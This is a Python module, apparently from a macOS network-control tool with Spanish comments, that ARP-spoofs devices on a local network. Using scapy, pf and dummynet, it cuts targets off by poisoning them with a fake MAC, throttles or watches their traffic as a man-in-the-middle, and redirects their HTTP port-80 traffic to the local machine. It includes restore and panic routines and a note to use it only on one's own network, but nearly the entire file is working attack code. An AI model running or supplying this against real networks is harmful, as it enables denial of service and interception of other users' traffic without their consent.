"""Control de dispositivos: echar (kick), limitar banda y priorizar.

Tecnica: ARP spoofing. La maquina se hace pasar por el gateway frente al
dispositivo objetivo (y viceversa). Segun el modo:

  - kick    -> envenena con una MAC inexistente: el trafico del objetivo cae
               a un agujero negro y pierde conexion. No reenvia nada.
  - limit   -> envenena con la MAC propia y reenvia (MITM). El trafico del
               objetivo atraviesa esta maquina, donde pf + dummynet (dnctl)
               le aplican un limite de ancho de banda real.

Todo es reversible: restore() devuelve la cache ARP a la verdad y panic()
lo limpia todo (ARP, reglas pf, pipes y forwarding). USAR SOLO EN TU RED.
"""
from __future__ import annotations

import os
import json
import shutil
import subprocess
import tempfile
import threading
import time
import math
from contextlib import suppress
from functools import wraps

from backend import scanner

FAKE_MAC = "de:ad:be:ef:13:37"   # MAC inexistente para el agujero negro (kick)
RESPOOF_INTERVAL = 2.0           # cada cuanto se reafirma el envenenamiento
MAX_POISON_TARGETS_PER_SECOND = 4.0  # evita rafagas al auditar muchos equipos
PF_ANCHOR = "com.apple/netnet"   # cuelga del wildcard que macOS ya carga
PIPE_FIRST = 62000               # rango reservado para no borrar pipes ajenos
PIPE_LAST = 62099
STATE_FILE = "/var/run/netnet-network-state.json"


def _bin(name: str, *fallbacks: str) -> str:
    return shutil.which(name) or next((f for f in fallbacks if os.path.exists(f)), name)


SYSCTL = _bin("sysctl", "/usr/sbin/sysctl")
PFCTL = _bin("pfctl", "/sbin/pfctl")
DNCTL = _bin("dnctl", "/usr/sbin/dnctl")


def _run(cmd: list[str], **kw) -> subprocess.CompletedProcess:
    return subprocess.run(cmd, capture_output=True, text=True, timeout=10, **kw)


def _pf_token_from(text: str) -> str | None:
    """Extrae el token que imprime `pfctl -E` (linea 'Token : <n>')."""
    for line in (text or "").splitlines():
        if "Token" in line and ":" in line:
            return line.split(":", 1)[1].strip()
    return None


def _serialized(method):
    """Serializa transiciones que comparten ARP, PF, pipes y forwarding."""
    @wraps(method)
    def wrapped(self, *args, **kwargs):
        with self.operation_lock:
            return method(self, *args, **kwargs)
    return wrapped


class Controller:
    def __init__(self, env) -> None:
        self.env = env
        self.iface = env.iface
        self.my_mac = env.mac
        self.gw_ip = env.gateway_ip
        self.gw_mac: str | None = None

        self.lock = threading.RLock()
        self.operation_lock = threading.RLock()
        # mac -> {"ip", "mode" (kick|limit|watch), "kbps", "pipe"}
        # Se indexa por MAC (no por IP): si un equipo cambia de IP por DHCP,
        # seguimos sabiendo que esta gestionado y reapuntamos con retarget().
        self.victims: dict[str, dict] = {}
        self._pipe_for: dict[str, int] = {}    # mac -> numero de pipe dummynet
        self._next_pipe = PIPE_FIRST

        self._stop = threading.Event()
        self._thread: threading.Thread | None = None
        self._fwd_saved: str | None = None
        self._redirect_saved: str | None = None
        self._pf_enabled = False
        self._pf_token: str | None = None

    # ---------------------------------------------------------------- ARP --- #
    def _scapy(self):
        from scapy.all import ARP, Ether, sendp, srp  # noqa
        return ARP, Ether, sendp, srp

    def resolve_mac(self, ip: str, timeout: float = 2.0) -> str | None:
        ARP, Ether, sendp, srp = self._scapy()
        try:
            ans, _ = srp(
                Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                timeout=timeout, iface=self.iface, verbose=0, retry=1,
            )
        except Exception:
            return None
        for _, r in ans:
            return r.hwsrc.lower()
        if getattr(self.env, "ip", None):
            return scanner.probe_neighbor(ip, self.iface, self.env.ip)
        return None

    def ensure_gw_mac(self) -> str | None:
        with self.lock:
            if not self.gw_mac:
                self.gw_mac = self.resolve_mac(self.gw_ip)
            return self.gw_mac

    def _send_poison(self, victim_ip: str, victim_mac: str, spoof_mac: str) -> bool:
        """Le dice a la victima que el gateway esta en spoof_mac, y al gateway
        que la victima esta en spoof_mac (envenenamiento bidireccional)."""
        ARP, Ether, sendp, _ = self._scapy()
        gw_mac = self.ensure_gw_mac()
        pkts = [
            Ether(dst=victim_mac) / ARP(op=2, psrc=self.gw_ip, hwsrc=spoof_mac,
                                        pdst=victim_ip, hwdst=victim_mac),
        ]
        if gw_mac:
            pkts.append(
                Ether(dst=gw_mac) / ARP(op=2, psrc=victim_ip, hwsrc=spoof_mac,
                                        pdst=self.gw_ip, hwdst=gw_mac)
            )
        try:
            sendp(pkts, iface=self.iface, verbose=0)
            return True
        except Exception:
            return False

    def _send_heal(self, victim_ip: str, victim_mac: str) -> None:
        """Restaura la verdad en la cache ARP de victima y gateway."""
        ARP, Ether, sendp, _ = self._scapy()
        gw_mac = self.ensure_gw_mac()
        if not gw_mac:                       # se perdio: reintenta resolverla
            self.gw_mac = None
            gw_mac = self.ensure_gw_mac()
        pkts = []
        if gw_mac:
            pkts.append(Ether(dst=victim_mac) / ARP(op=2, psrc=self.gw_ip, hwsrc=gw_mac,
                                                    pdst=victim_ip, hwdst=victim_mac))
            pkts.append(Ether(dst=gw_mac) / ARP(op=2, psrc=victim_ip, hwsrc=victim_mac,
                                                pdst=self.gw_ip, hwdst=gw_mac))
        else:
            # Sin MAC del gateway: forzamos a la victima a reaprenderla pidiendo
            # por broadcast quien tiene gw_ip (el gateway real respondera).
            pkts.append(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, psrc=victim_ip, pdst=self.gw_ip))
        try:
            for _ in range(5):
                sendp(pkts, iface=self.iface, verbose=0)
                time.sleep(0.2)
        except Exception:
            pass

    # ------------------------------------------------------------- bucle --- #
    def start(self) -> None:
        with self.lock:
            if self._thread and self._thread.is_alive():
                return
            self._stop.clear()
            self._thread = threading.Thread(target=self._loop, daemon=True, name="spoof")
            self._thread.start()

    def _loop(self) -> None:
        """Reafirma el ARP de forma repartida, nunca en una rafaga por ciclo."""
        while not self._stop.is_set():
            with self.lock:
                items = list(self.victims.items())
            if not items:
                if self._stop.wait(0.5):
                    break
                continue
            spacing = max(
                1.0 / MAX_POISON_TARGETS_PER_SECOND,
                RESPOOF_INTERVAL / len(items),
            )
            for mac, v in items:
                if self._stop.wait(spacing):
                    break
                self.expire_targets()
                # El objetivo pudo restaurarse o cambiar de modo durante la espera.
                with self.lock:
                    current = self.victims.get(mac)
                    if current is None:
                        continue
                    v = dict(current)
                spoof_mac = FAKE_MAC if v["mode"] == "kick" else self.my_mac
                self._send_poison(v["ip"], mac, spoof_mac)
        self._thread = None

    # ----------------------------------------------------------- acciones -- #
    @_serialized
    def kick(self, ip: str, mac: str, *, expires_in: float | None = None) -> dict:
        if not self.ensure_gw_mac():
            return {"ok": False, "error": "No se pudo resolver la MAC del gateway"}
        with self.lock:
            previous_http = self.victims.get(mac,{}).get('mode') == 'http'
            previous_pipe = self._pipe_for.pop(mac, None)
            self.victims[mac] = {"ip": ip, "mode": "kick", "kbps": None, "pipe": None,
                                 "deadline": time.monotonic() + expires_in if expires_in else None}
        if previous_pipe is not None or previous_http:
            self._delete_pipes([previous_pipe])
            if not self._apply_pf():
                self.restore(mac)
                return {"ok": False, "error": "No se pudo retirar la regla anterior"}
        if self._send_poison(ip, mac, FAKE_MAC) is False:
            self.restore(mac)
            return {"ok": False, "error": "No se pudo enviar ARP en esta interfaz"}
        self.start()
        return {"ok": True, "mode": "kick", "ip": ip}

    @_serialized
    def limit(self, ip: str, mac: str, kbps: int, *, delay_ms: int = 0,
              loss_pct: float = 0.0, expires_in: float | None = None) -> dict:
        if not 0 <= kbps <= 1_000_000 or not 0 <= delay_ms <= 2000 or not math.isfinite(loss_pct) or not 0 <= loss_pct <= 25:
            return {"ok": False, "error": "Parámetros de red fuera de rango"}
        if not self.ensure_gw_mac():
            return {"ok": False, "error": "No se pudo resolver la MAC del gateway"}
        if not self._enable_forwarding():
            return {"ok": False, "error": "No se pudo habilitar el reenvio IP"}
        with self.lock:
            pipe = self._pipe_for.get(mac)
            if pipe is None:
                pipe = next((p for p in range(PIPE_FIRST, PIPE_LAST + 1)
                             if p not in self._pipe_for.values()), None)
                if pipe is None:
                    if not self.victims:
                        self._disable_forwarding()
                    return {"ok": False, "error": "Se alcanzo el limite de controles activos"}
                self._pipe_for[mac] = pipe
            self.victims[mac] = {"ip": ip, "mode": "limit", "kbps": kbps, "pipe": pipe,
                                 "deadline": time.monotonic() + expires_in if expires_in else None}
        if not self._configure_pipe(pipe, kbps, delay_ms, loss_pct) or not self._apply_pf():
            with self.lock:
                self.victims.pop(mac, None)
                self._pipe_for.pop(mac, None)
            self._delete_pipes([pipe])
            if not self.victims:
                self._teardown_pf()
                self._disable_forwarding()
            else:
                self._apply_pf()
            return {"ok": False, "error": "No se pudo aplicar el limite de ancho de banda"}
        if self._send_poison(ip, mac, self.my_mac) is False:
            self.restore(mac)
            return {"ok": False, "error": "No se pudo enviar ARP en esta interfaz"}
        self.start()
        return {"ok": True, "mode": "limit", "ip": ip, "kbps": kbps}

    @_serialized
    def watch(self, ip: str, mac: str, *, immediate: bool = True, expires_in: float | None = None) -> dict:
        """Intercepta sin limitar, solo para medir el consumo del equipo."""
        if not self.ensure_gw_mac():
            return {"ok": False, "error": "No se pudo resolver la MAC del gateway"}
        if not self._enable_forwarding():
            return {"ok": False, "error": "No se pudo habilitar el reenvio IP"}
        with self.lock:
            previous_http = self.victims.get(mac,{}).get('mode') == 'http'
            previous_pipe = self._pipe_for.pop(mac, None)
            self.victims[mac] = {"ip": ip, "mode": "watch", "kbps": None, "pipe": None,
                                 "deadline": time.monotonic() + expires_in if expires_in else None}
        if previous_pipe is not None or previous_http:
            self._delete_pipes([previous_pipe])
            if not self._apply_pf():
                self.restore(mac)
                return {"ok": False, "error": "No se pudo retirar la regla anterior"}
        # Las auditorias masivas dejan la primera emision al bucle espaciado.
        if immediate:
            if self._send_poison(ip, mac, self.my_mac) is False:
                self.restore(mac)
                return {"ok": False, "error": "No se pudo enviar ARP en esta interfaz"}
        self.start()
        return {"ok": True, "mode": "watch", "ip": ip}

    @_serialized
    def http_trick(self, ip: str, mac: str, port: int, seconds: int) -> dict:
        """Solo TCP/80 del objetivo; HTTPS no tiene reglas de redirección."""
        if not 1024 <= port <= 65535 or not 5 <= seconds <= 120:
            return {'ok':False,'error':'Puerto o duración HTTP inválidos'}
        if not self.ensure_gw_mac() or not self._enable_forwarding():
            return {'ok':False,'error':'No se pudo preparar el reenvío HTTP'}
        with self.lock:
            pipe = self._pipe_for.pop(mac,None)
            self.victims[mac] = {'ip':ip,'mode':'http','kbps':None,'pipe':None,
                                 'http_port':port,'deadline':time.monotonic()+seconds}
        if pipe is not None: self._delete_pipes([pipe])
        if not self._apply_pf():
            self.restore(mac)
            return {'ok':False,'error':'No se pudo instalar la redirección HTTP en PF'}
        if self._send_poison(ip,mac,self.my_mac) is False:
            self.restore(mac)
            return {'ok':False,'error':'No se pudo enviar ARP en esta interfaz'}
        self.start()
        return {'ok':True,'mode':'http'}

    @_serialized
    def restore(self, mac: str, *, current_owner_mac: str | None = None) -> dict:
        with self.lock:
            v = self.victims.pop(mac, None)
            pipe = self._pipe_for.pop(mac, None)
        if v:
            self._send_heal(v["ip"], current_owner_mac or mac)
            self._apply_pf()
        if pipe is not None:
            self._delete_pipes([pipe])
        if not self.victims:
            self._disable_forwarding()
        return {"ok": True, "mac": mac}

    def expire_targets(self) -> list[str]:
        """Caducidad con reloj monótono, independiente del refresco del navegador."""
        with self.operation_lock:
            with self.lock:
                expired = [mac for mac, v in self.victims.items()
                           if v.get("deadline") and time.monotonic() >= v["deadline"]]
            for mac in expired:
                self.restore(mac)
            return expired

    @_serialized
    def retarget(self, mac: str, new_ip: str) -> str | None:
        """Si una victima cambia de IP (DHCP), cura la IP vieja y reapunta el
        envenenamiento (y pf) a la nueva. Evita seguir envenenando una IP que ya
        no es suya y que podria heredar otro equipo."""
        with self.lock:
            v = self.victims.get(mac)
            if not v or not new_ip or v["ip"] == new_ip:
                return None
            old_ip, mode = v["ip"], v["mode"]
            v["ip"] = new_ip
        self._send_heal(old_ip, mac)
        if mode in ("limit", "http"):
            self._apply_pf()
        spoof_mac = FAKE_MAC if mode == "kick" else self.my_mac
        self._send_poison(new_ip, mac, spoof_mac)
        return old_ip

    @_serialized
    def panic(self) -> dict:
        """Restaura absolutamente todo: ARP, pf, pipes y forwarding."""
        with self.lock:
            items = list(self.victims.items())
            self.victims.clear()
        for mac, v in items:
            self._send_heal(v["ip"], mac)
        self._teardown_pf()
        self._delete_pipes(self._pipe_for.values())
        self._disable_forwarding()
        with self.lock:
            self._pipe_for.clear()
            self._next_pipe = PIPE_FIRST
        return {"ok": True, "restored": len(items)}

    @_serialized
    def stop(self) -> None:
        self._stop.set()
        self.panic()

    # --------------------------------------------------------- forwarding -- #
    def _sysctl_get(self, key: str) -> str | None:
        r = _run([SYSCTL, "-n", key])
        return r.stdout.strip() if r.returncode == 0 else None

    def _enable_forwarding(self) -> bool:
        with self.lock:
            if self._fwd_saved is not None:
                return True
            fwd_saved = self._sysctl_get("net.inet.ip.forwarding")
            redirect_saved = self._sysctl_get("net.inet.ip.redirect")
            if fwd_saved not in ("0", "1") or redirect_saved not in ("0", "1"):
                return False
            self._fwd_saved = fwd_saved
            self._redirect_saved = redirect_saved
            try:
                with open(STATE_FILE, "w", encoding="ascii") as fh:
                    json.dump({"forwarding": fwd_saved, "redirect": redirect_saved}, fh)
                os.chmod(STATE_FILE, 0o600)
            except OSError:
                self._fwd_saved = None
                self._redirect_saved = None
                return False
            fwd = _run([SYSCTL, "-w", "net.inet.ip.forwarding=1"])
            rdr = _run([SYSCTL, "-w", "net.inet.ip.redirect=0"])
            ok = fwd.returncode == 0 and rdr.returncode == 0
            if not ok:
                self._disable_forwarding()
            return ok

    def _disable_forwarding(self) -> None:
        # Sin estado guardado no tocamos ajustes que pueden pertenecer a VPN,
        # comparticion de Internet u otro software. Los crashes se recuperan
        # mediante el marcador en cleanup_on_start().
        with self.lock:
            if self._fwd_saved is None or self._redirect_saved is None:
                return
            fwd = self._fwd_saved
            rdr = self._redirect_saved
            _run([SYSCTL, "-w", f"net.inet.ip.forwarding={fwd}"])
            _run([SYSCTL, "-w", f"net.inet.ip.redirect={rdr}"])
            self._fwd_saved = None
            self._redirect_saved = None
            with suppress(OSError):
                os.unlink(STATE_FILE)

    def _restore_crash_state(self) -> None:
        """Restaura sysctl solo si una ejecucion previa dejo nuestro marcador."""
        try:
            with open(STATE_FILE, "r", encoding="ascii") as fh:
                saved = json.load(fh)
            fwd = str(saved.get("forwarding"))
            rdr = str(saved.get("redirect"))
            if fwd in ("0", "1") and rdr in ("0", "1"):
                _run([SYSCTL, "-w", f"net.inet.ip.forwarding={fwd}"])
                _run([SYSCTL, "-w", f"net.inet.ip.redirect={rdr}"])
        except (OSError, ValueError, TypeError):
            pass
        finally:
            with suppress(OSError):
                os.unlink(STATE_FILE)

    def cleanup_on_start(self) -> None:
        """Borra residuos de una ejecucion anterior que no cerro bien: vacia el
        anchor pf y los pipes de dummynet y deja forwarding/redirect en su valor
        seguro. Evita que un reinizio en caliente deje la red a medio interceptar
        (con el forwarding pegado en 1, que ralentiza)."""
        _run([PFCTL, "-a", PF_ANCHOR, "-F", "all"])
        self._delete_pipes(range(PIPE_FIRST, PIPE_LAST + 1))
        self._restore_crash_state()

    # ----------------------------------------------------- pf + dummynet -- #
    def _configure_pipe(self, pipe: int, kbps: int, delay_ms: int = 0, loss_pct: float = 0) -> bool:
        return _run(
            [DNCTL, "pipe", str(pipe), "config", "bw", f"{kbps}Kbit/s",
             "delay", str(delay_ms), "plr", f"{loss_pct / 100:.6f}"]
        ).returncode == 0

    def _apply_pf(self) -> bool:
        """Carga solo nuestro sub-anchor; nunca reemplaza el ruleset principal.

        `/etc/pf.conf` ya declara los wildcards `com.apple/*`, incluido el de
        dummynet, por lo que `com.apple/netnet` queda referenciado sin borrar
        reglas dinamicas del sistema o de otras aplicaciones.
        """
        with self.lock:
            limits = [v for v in self.victims.values() if v["mode"] == "limit"]
            body = [f'rdr pass on {self.iface} inet proto tcp from {v["ip"]} to any port 80 -> {self.env.ip} port {v["http_port"]}'
                    for v in self.victims.values() if v['mode']=='http']
            for v in limits:
                ip, p = v["ip"], v["pipe"]
                body.append(f"dummynet in quick from {ip} to any pipe {p}")
                body.append(f"dummynet out quick from any to {ip} pipe {p}")
            if not body:
                self._teardown_pf()
                return True
            if not self._pf_enabled:
                r = _run([PFCTL, "-E"])
                if r.returncode != 0:
                    return False
                self._pf_token = _pf_token_from(r.stderr)
                self._pf_enabled = True
            with tempfile.NamedTemporaryFile("w", suffix=".conf", delete=False) as fh:
                fh.write("\n".join(body) + "\n")
                path = fh.name
            try:
                return _run([PFCTL, "-a", PF_ANCHOR, "-f", path]).returncode == 0
            finally:
                with suppress(OSError):
                    os.unlink(path)

    def _teardown_pf(self) -> None:
        """Vacia el anchor y, si lo habiamos activado, restaura el ruleset del
        sistema (/etc/pf.conf) y suelta la referencia de pf (pfctl -X)."""
        _run([PFCTL, "-a", PF_ANCHOR, "-F", "all"])
        if self._pf_enabled:
            if self._pf_token:
                _run([PFCTL, "-X", self._pf_token])
                self._pf_token = None
            self._pf_enabled = False

    def _delete_pipes(self, pipes) -> None:
        nums = sorted({int(p) for p in pipes if p is not None})
        if nums:
            _run([DNCTL, "-q", "pipe", "delete", *map(str, nums)])

    # ------------------------------------------------------------- estado -- #
    def status(self) -> dict:
        with self.lock:
            return {
                "gateway_mac": self.gw_mac,
                "victims": {mac: {"ip": v["ip"], "mode": v["mode"], "kbps": v["kbps"]} for mac, v in self.victims.items()},
            }
